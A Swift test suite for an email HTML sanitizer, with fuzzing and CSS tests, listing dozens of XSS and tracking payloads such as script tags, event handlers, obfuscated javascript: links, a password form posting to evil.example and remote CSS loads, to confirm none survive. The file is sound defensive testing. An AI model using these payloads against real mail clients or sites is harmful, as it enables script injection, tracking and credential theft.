import Foundation
import Testing
@testable import PostKit

/// Mail is written by strangers. Each of these tries to run script, phone home, or restyle the app;
/// after sanitizing, none of it may survive in a form WebKit would act on.
@Suite struct HostileHTMLTests {
    static let attacks: [String] = [
        #"<script>alert(1)</script>"#,
        #"<SCRIPT SRC=https://evil.example/x.js></SCRIPT>"#,
        #"<scr<script>ipt>alert(1)</scr</script>ipt>"#,
        #"<img src=x onerror=alert(1)>"#,
        #"<img src="x" ONERROR="alert(1)">"#,
        #"<img/src=x/onerror=alert(1)>"#,
        "<img src=x\nonerror=alert(1)>",
        "<img src=x\tonerror=alert(1)>",
        #"<svg onload=alert(1)><circle r=1/></svg>"#,
        #"<svg><script>alert(1)</script></svg>"#,
        #"<body onload=alert(1)>"#,
        #"<a href="javascript:alert(1)">x</a>"#,
        #"<a href="JaVaScRiPt:alert(1)">x</a>"#,
        #"<a href="&#106;avascript:alert(1)">x</a>"#,
        #"<a href=" javascript:alert(1)">x</a>"#,
        #"<a href="jav&#x09;ascript:alert(1)">x</a>"#,
        #"<a href="data:text/html,<script>alert(1)</script>">x</a>"#,
        #"<a href="vbscript:msgbox(1)">x</a>"#,
        #"<iframe src="https://evil.example"></iframe>"#,
        #"<object data="https://evil.example/x.swf"></object>"#,
        #"<embed src="https://evil.example/x.swf">"#,
        #"<form action="https://evil.example/steal"><input name=p type=password></form>"#,
        #"<meta http-equiv="refresh" content="0;url=https://evil.example">"#,
        #"<base href="https://evil.example/">"#,
        #"<link rel=stylesheet href="https://evil.example/x.css">"#,
        #"<style>@import url(https://evil.example/x.css);</style>"#,
        #"<style>@import 'https://evil.example/x.css';</style>"#,
        #"<style>body{background:url(https://evil.example/open.gif)}</style>"#,
        #"<style>body{background:URL( "https://evil.example/open.gif" )}</style>"#,
        #"<style>body{background:u\72l(https://evil.example/open.gif)}</style>"#,
        #"<div style="background-image:url('https://evil.example/p.gif')">x</div>"#,
        #"<div style="background:url(//evil.example/p.gif)">x</div>"#,
        #"<img src="//evil.example/pixel.gif">"#,
        #"<img srcset="https://evil.example/a.gif 1x, https://evil.example/b.gif 2x">"#,
        #"<picture><source srcset="https://evil.example/a.webp"><img src="x"></picture>"#,
        #"<video poster="https://evil.example/p.jpg" src="https://evil.example/v.mp4"></video>"#,
        #"<audio src="https://evil.example/a.mp3"></audio>"#,
        #"<input type=image src="https://evil.example/i.gif">"#,
        #"<table background="https://evil.example/bg.gif"><tr><td>x</td></tr></table>"#,
        #"<td background="https://evil.example/bg.gif">x</td>"#,
        #"<body background="https://evil.example/bg.gif">"#,
        #"<img src="https://evil.example/a.gif" width=1 height=1>"#,
        #"<!--[if mso]><img src="https://evil.example/mso.gif"><![endif]-->"#,
        #"<math><mtext><img src=x onerror=alert(1)></mtext></math>"#,
        #"<div onmouseover="alert(1)">hover</div>"#,
        #"<x onclick=alert(1)>x</x>"#,
        #"<a href="https://good.example" ping="https://evil.example/ping">x</a>"#,
        #"<img src="cid:abc" lowsrc="https://evil.example/l.gif">"#,
        #"<link rel=prefetch href="https://evil.example/">"#,
        #"<svg><image href="https://evil.example/s.png"/></svg>"#,
        #"<svg><use xlink:href="https://evil.example/s.svg#a"/></svg>"#,
        #"<style>@font-face{font-family:x;src:url(https://evil.example/f.woff)}</style>"#,
    ]

    static let remote = try! Regex(#"(?i)(https?:)?//evil\.example"#)
    static let handler = try! Regex(#"(?i)<[^>]*[\s/"']on[a-z]+\s*="#)
    static let script = try! Regex(#"(?i)<\s*script|javascript:|vbscript:|data:text/html"#)
    static let dangerous = try! Regex(#"(?i)<\s*(iframe|object|embed|form|meta|base|link|frame|applet)\b"#)
    static let cssImport = try! Regex(#"(?i)@import"#)

    @Test(arguments: attacks)
    func nothingHostileSurvives(_ attack: String) {
        let out = HTMLSanitizer.sanitize("<p>hello</p>" + attack + "<p>bye</p>", options: SanitizeOptions()).html
        #expect(out.firstMatch(of: Self.script) == nil, "script survived: \(out)")
        #expect(out.firstMatch(of: Self.handler) == nil, "handler survived: \(out)")
        #expect(out.firstMatch(of: Self.dangerous) == nil, "tag survived: \(out)")
        #expect(out.firstMatch(of: Self.cssImport) == nil, "@import survived: \(out)")
        #expect(out.firstMatch(of: Self.remote) == nil, "remote URL survived: \(out)")
        #expect(out.contains("hello") && out.contains("bye"), "ate the surrounding text: \(out)")
    }

    /// With remote content allowed, images may load, but script and handlers still may not.
    @Test(arguments: attacks)
    func allowingImagesNeverAllowsScript(_ attack: String) {
        let out = HTMLSanitizer.sanitize(attack, options: SanitizeOptions(allowRemote: true)).html
        #expect(out.firstMatch(of: Self.script) == nil, "script survived: \(out)")
        #expect(out.firstMatch(of: Self.handler) == nil, "handler survived: \(out)")
        #expect(out.firstMatch(of: Self.dangerous) == nil, "tag survived: \(out)")
    }

    /// The page wrapper's CSP is the second wall: no script, and no remote anything unless allowed.
    @Test func documentPolicyBlocksEverythingRemote() {
        let r = EmailDocument.render(html: "<p>x</p>", text: nil, options: .init(sanitize: SanitizeOptions(), dark: .off, hideQuotes: true))
        #expect(r.html.contains("default-src 'none'"))
        #expect(r.html.contains("script-src 'none'"))
        #expect(!EmailDocument.csp(false).contains("http"))
    }

    /// Pathological input must not hang the sanitizer (regex backtracking) or blow up its output.
    @Test func pathologicalInputStaysFast() {
        let cases = [
            String(repeating: "<", count: 200_000),
            String(repeating: "<a ", count: 50_000),
            String(repeating: "<div style=\"", count: 20_000),
            "<img " + String(repeating: "a=b ", count: 50_000) + ">",
            String(repeating: "<!--", count: 50_000),
            String(repeating: "&#", count: 100_000),
            "<style>" + String(repeating: "url(", count: 50_000),
            String(repeating: "<table><tr><td>", count: 20_000),
        ]
        for c in cases {
            let start = Date()
            let out = HTMLSanitizer.sanitize(c, options: SanitizeOptions()).html
            let secs = Date().timeIntervalSince(start)
            #expect(secs < 2, "took \(secs)s on \(c.prefix(20))…")
            #expect(out.utf8.count < c.utf8.count * 4 + 1000)
        }
    }

    @Test func bigRealisticNewsletterIsQuick() {
        let block = """
        <table width="600" style="background:#fff"><tr><td style="padding:12px;font-family:Arial">
        <a href="https://click.example.com/ls/click?upn=abc&utm_source=news&utm_medium=email">Read more about the thing</a>
        <img src="https://images.example.com/hero.png" width="560" height="200" alt="hero">
        <img src="https://open.mailstat.example/o.gif?u=123" width="1" height="1">
        </td></tr></table>
        """
        let html = String(repeating: block, count: 2_000) // ~1 MB
        let start = Date()
        let r = HTMLSanitizer.sanitize(html, options: SanitizeOptions())
        let secs = Date().timeIntervalSince(start)
        #expect(secs < 1.5, "1 MB newsletter took \(secs)s")
        #expect(r.blockedRemote >= 2_000)
        #expect(r.links.count == 2_000)
    }
}

/// Random documents built from hostile fragments. The checks look at the output with plain pattern
/// matching, independent of the sanitizer's own tokenizer, so a parsing bug can't hide itself.
@Suite struct SanitizerFuzzTests {
    struct SplitMix: RandomNumberGenerator {
        var state: UInt64
        mutating func next() -> UInt64 {
            state &+= 0x9E3779B97F4A7C15
            var z = state
            z = (z ^ (z >> 30)) &* 0xBF58476D1CE4E5B9
            z = (z ^ (z >> 27)) &* 0x94D049BB133111EB
            return z ^ (z >> 31)
        }
    }

    static let pieces = [
        "<", ">", "</", "/>", "\"", "'", "=", " ", "\n", "\t", "/", "x", "hello", "&", "&#", ";", "&#106;", "&#x6A", "&colon;", "&Tab;",
        "<a", "<a ", "</a>", "<img", "<IMG ", "<img src=", " src=", " SRC=", " href=", " style=", " srcset=", " background=", " lowsrc=",
        " onerror=", " onload", "on", "error", "alert(1)", "javascript:", "java\tscript:", "JaVaScRiPt:", "vbscript:", "data:text/html,",
        "data:image/png;base64,AAAA", "data:image/svg+xml,", "cid:x", "https://evil.example/p.gif", "//evil.example/x", "http://evil.example",
        "<!--", "-->", "<!-->", "<!", "<?", "<![CDATA[", "]]>", "<style>", "</style>", "<STYLE>", "url(", ")", "@import ", "\\75 rl(", "u\\72l(",
        "<svg>", "</svg>", "<math>", "<script>", "</script>", "<iframe>", "</iframe", "<object>", "<embed>", "<base href=", "<meta ",
        "<form>", "<input type=image src=", "<table", "<td", "</td>", "<div", "<p>", "<br>", "<textarea>", "</textarea>", "<title>",
        "<noscript>", "<template>", "<blockquote type=cite>", "<span class=gmail_quote>", "image-set(", "<o:p>", "\u{0}", "é", "🙂",
    ]

    static let tagName = try! Regex(#"<\s*/?\s*([A-Za-z][^\s/>]*)"#)
    static let attrName = try! Regex(#"\s([^\s="'<>/]+)=""#)
    static let hrefValue = try! Regex(#"\shref="([^"]*)""#)
    static let srcValue = try! Regex(#"\ssrc="([^"]*)""#)
    static let anyTag = try! Regex(#"<[A-Za-z][^>]*>"#)
    static let attrPair = try! Regex(#"\s([^\s="'<>/]+)="([^"]*)""#)
    static let cssURL = try! Regex(#"(?i)url\(\s*['"]?\s*(https?:|//)"#)
    static let cssImport = try! Regex(#"(?i)@import"#)
    static let cssQuoted = try! Regex(#"(?i)['"][ \t]*(https?:)?//evil"#)
    static let titleAttr = try! Regex(#"\stitle="[^"]*""#)
    static let linkAttrs = try! Regex(#"\s(href="post-link:\d+"|title="[^"]*")"#)
    static let styleAttr = try! Regex(#"\sstyle="([^"]*)""#)

    static func allowedAttr(_ a: String) -> Bool {
        HTMLSanitizer.allowedAttrs.contains(a) || a.hasPrefix("aria-")
            || ["href", "src", "srcset", "background", "data-post-blocked"].contains(a)
    }

    @Test func randomHostileDocuments() {
        // POST_FUZZ_ROUNDS and POST_FUZZ_SEED run it longer or differently: `POST_FUZZ_ROUNDS=100000 swift test --filter Fuzz`.
        let env = ProcessInfo.processInfo.environment
        var rng = SplitMix(state: env["POST_FUZZ_SEED"].flatMap { UInt64($0) } ?? 0xC0FFEE)
        var worst = 0.0
        for round in 0..<(env["POST_FUZZ_ROUNDS"].flatMap(Int.init) ?? 3_000) {
            let n = Int.random(in: 1...400, using: &rng)
            var doc = ""
            for _ in 0..<n { doc += Self.pieces.randomElement(using: &rng)! }

            let start = Date()
            let out = HTMLSanitizer.sanitize(doc, options: SanitizeOptions()).html
            worst = max(worst, Date().timeIntervalSince(start))

            // Strip <style> contents before looking at tags (CSS isn't markup, and `<` in it is escaped).
            var markup = ""
            var css = ""
            var rest = Substring(out)
            while let open = rest.range(of: "<style>") {
                markup += rest[..<open.upperBound]
                guard let close = rest[open.upperBound...].range(of: "</style>") else { rest = ""; break }
                css += rest[open.upperBound..<close.lowerBound] + "\n"
                rest = rest[close.lowerBound...]
                markup += "</style>"
                rest = rest.dropFirst("</style>".count)
            }
            markup += rest
            for m in markup.matches(of: Self.tagName) {
                let name = String(markup[m.output[1].range!]).lowercased()
                #expect(HTMLSanitizer.allowedTags.contains(name), "round \(round): tag <\(name)> in \(out.prefix(300)) from \(doc.prefix(300))")
            }
            // Attributes read as whole name="value" pairs, left to right, so text inside a value can't pose as one.
            for t in markup.matches(of: Self.anyTag) {
                let tag = String(markup[t.range])
                for m in tag.matches(of: Self.attrPair) {
                    let a = String(tag[m.output[1].range!]).lowercased()
                    let v = String(tag[m.output[2].range!])
                    #expect(Self.allowedAttr(a), "round \(round): attribute \(a) in \(tag)")
                    if a == "href" { #expect(v.hasPrefix("post-link:"), "round \(round): raw href in \(tag)") }
                    if a == "src" { #expect(HTMLSanitizer.isInlineImage(v), "round \(round): src in \(tag)") }
                }
            }
            // Text may mention a URL; nothing in a tag (but a link's title) or in CSS may point at one.
            for m in markup.matches(of: Self.anyTag) {
                var tag = String(markup[m.range]).replacing(Self.titleAttr, with: "")
                // Style values are CSS: they get the CSS checks below, not this one.
                for st in tag.matches(of: Self.styleAttr) { css += HTMLText.decodeEntities(String(tag[st.output[1].range!])) + "\n" }
                tag = tag.replacing(Self.styleAttr, with: "")
                #expect(!tag.lowercased().contains("evil.example"), "round \(round): remote URL in tag \(tag)")
            }
            // The shapes in CSS that load something: url(http…), url(//…), @import, image-set("http…").
            for check in [Self.cssURL, Self.cssImport, Self.cssQuoted] {
                if let m = css.firstMatch(of: check) {
                    let lo = css.index(m.range.lowerBound, offsetBy: -40, limitedBy: css.startIndex) ?? css.startIndex
                    let hi = css.index(m.range.upperBound, offsetBy: 60, limitedBy: css.endIndex) ?? css.endIndex
                    Issue.record("round \(round): loadable CSS …\(css[lo..<hi])… from \(doc)")
                }
            }
            let again = HTMLSanitizer.sanitize(out, options: SanitizeOptions(cleanLinks: false)).html
            // A second pass drops post's own `post-link:N` targets (they aren't web links), so compare without them.
            func norm(_ h: String) -> String { h.replacing(Self.linkAttrs, with: "") }
            if norm(again) != norm(out) {
                Issue.record("round \(round): not stable:\n\(out.debugDescription)\nvs\n\(again.debugDescription)\nfrom\n\(doc.debugDescription)")
            }
        }
        #expect(worst < 0.05, "slowest document took \(worst)s")
    }
}

@Suite struct CSSTests {
    @Test func unclosedStringEndsAtTheLine() {
        var n = 0
        let out = HTMLSanitizer.cleanCSS("a{content:\"oops\nb{background:url(https://evil.example/x.gif)}", allowRemote: false, blocked: &n)
        #expect(!out.contains("evil.example"))
        #expect(n == 1)
    }

    @Test func escapedQuotesStayInsideStrings() {
        var n = 0
        let out = HTMLSanitizer.cleanCSS(#"a{content:"say \"hi\""} b{background:url("https://evil.example/\")x.gif")}"#, allowRemote: false, blocked: &n)
        #expect(!out.contains("evil.example"))
        #expect(out.contains(#"say \"hi\""#))
    }

    @Test func legitimateCSSSurvives() {
        var n = 0
        let css = "body{font-family:'Helvetica Neue',Arial;color:#333} .icon:before{content:\"\\201C\"} td{background:url(data:image/png;base64,AAAA)}"
        let out = HTMLSanitizer.cleanCSS(css, allowRemote: false, blocked: &n)
        #expect(out == css)
        #expect(n == 0)
    }
}
